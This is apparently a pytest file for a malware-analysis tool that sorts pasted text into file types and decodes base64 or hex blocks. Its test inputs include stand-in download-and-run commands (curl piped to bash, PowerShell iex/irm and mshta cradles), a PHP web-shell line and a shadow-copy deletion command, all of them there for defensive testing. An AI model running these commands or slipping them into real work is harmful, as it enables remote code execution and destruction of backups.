"""A pasted text becomes a file of its kind and a case. Every host is invented."""

from __future__ import annotations

import time
import base64

import pytest

from docutracex import pasted

B64 = base64.b64encode("Invoke-WebRequest https://facturas.example/a -OutFile a.exe; $x = 1".encode("utf-16-le")).decode()


@pytest.mark.parametrize(("text", "kind"), [
    ("mshta https://facturas.example/a # No soy un robot", "batch"),
    ("powershell -w hidden -c iwr https://facturas.example/a", "batch"),
    ('"C:\\Windows\\System32\\cmd.exe" /c start calc', "batch"),
    ("$u = 'https://facturas.example/a'\nInvoke-WebRequest $u -OutFile a.exe", "powershell"),
    ("iex (irm facturas.example/a)", "powershell"),
    ('Set s = CreateObject("WScript.Shell")\ns.Run "calc"', "vbscript"),
    ("var a = 1;\nfunction f(x) { return x === a; }", "javascript"),
    ("import os\nimport base64\nexec(base64.b64decode('eA=='))", "python"),
    ("#!/bin/sh\ncurl -s https://facturas.example/a | sh", "shell"),
    ("curl -fsSL https://facturas.example/a | bash", "shell"),
    ("echo 'aWQK' | base64 -d | bash", "shell"),
    ("<?php system($_GET['c']); ?>", "php"),
    ("<!DOCTYPE html><html><body>hola</body></html>", "html"),
    ("Received: from a.example by b.example; Mon, 15 Jun 2026 09:12:05 +0200\nFrom: Ana <ana@a.example>\nSubject: Factura\n", "email"),
    ("Hola Ana: te mando la factura de junio. Un saludo.", "text"),
    ("Nota: mañana\nReunión a las 9", "text"),
])
def test_what_a_text_is(text: str, kind: str) -> None:
    assert pasted.guess(text) == kind
    assert pasted.to_file(text)["name"] == "pasted" + pasted.KINDS[kind][0]


def test_blocks_are_decoded_once() -> None:
    f = pasted.to_file(B64)
    assert f["info"]["decoded"] == "base64" and f["name"] == "pasted.ps1" and b"facturas.example" in f["data"] and b"\0" not in f["data"]
    exe = pasted.to_file(base64.b64encode(b"MZ" + bytes(range(60))).decode())
    assert exe["name"] == "pasted.exe" and exe["data"].startswith(b"MZ")
    assert pasted.to_file((b"%PDF-1.4 " + b"x" * 30).hex(" "))["name"] == "pasted.pdf"


@pytest.mark.parametrize("text", ["d41d8cd98f00b204e9800998ecf8427e", "a" * 64, "https://facturas.example/a", "contabilidadyfacturacion"])
def test_a_hash_or_a_word_is_not_a_block(text: str) -> None:
    assert "decoded" not in pasted.to_file(text)["info"]


def test_the_analyst_says_what_it_is() -> None:
    f = pasted.to_file("start notepad", "powershell", "orden: del/correo")
    assert f["name"] == "orden_ del_correo.ps1" and f["info"] == {"kind": "powershell", "guessed": False, "label": "PowerShell"}
    with pytest.raises(pasted.PasteError):
        pasted.to_file("  \n")
    with pytest.raises(pasted.PasteError):
        pasted.to_file("a", "exe")


def test_the_whole_way(tmp_path, monkeypatch) -> None:
    from fastapi.testclient import TestClient

    from docutracex.app import create_app
    from docutracex.config import settings
    monkeypatch.setattr(settings, "cases_dir", tmp_path)
    with TestClient(create_app()) as c:
        r = c.post("/api/cases/text", json={"text": "vssadmin delete " + "shadows /all /quiet", "tool": "hex"})
        assert r.status_code == 201, r.text
        m = r.json()
        assert m["original"]["filename"] == "pasted.bat" and m["pasted"]["label"].startswith("Windows")
        assert c.get("/api/cases").json()[0]["pasted"].startswith("Windows")
        assert c.post("/api/cases/text", json={"text": ""}).status_code == 400


@pytest.mark.parametrize("text", ["\n" * 300_000 + "x", "x" + "\n" * 300_000, "x" + " " * 300_000, "A" * 300_000, "+" * 300_000 + "!", "function" + " " * 300_000,
                                  "def a(" * 50_000, "a: b\n" * 60_000, "|" + "\t" * 300_000, "cmd " * 70_000, "data:" + "+" * 300_000, "\r\n \t" * 70_000])
def test_a_text_made_to_be_slow_is_read_at_once(text: str) -> None:
    t = time.monotonic()
    pasted.guess(text)
    pasted._decode(text)
    assert time.monotonic() - t < 2
